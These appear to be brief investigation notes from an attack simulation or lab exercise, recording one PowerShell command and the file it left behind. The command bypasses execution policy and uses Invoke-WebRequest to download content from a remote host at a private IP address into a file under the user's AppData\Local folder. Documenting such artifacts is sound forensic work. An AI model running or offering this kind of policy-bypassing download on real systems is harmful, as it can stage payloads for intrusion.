# Investigation Notes

Key command executed during attack simulation:

powershell -ExecutionPolicy Bypass -Command "Invoke-WebRequest -Uri http://192.168.159.128:8080 -OutFile C:\Users\user1\AppData\Local\tempfile2.txt"

Purpose:
- Retrieve content from remote server
- Save response locally

Observed artifact:
tempfile2.txt

Location:
C:\Users\user1\AppData\Local\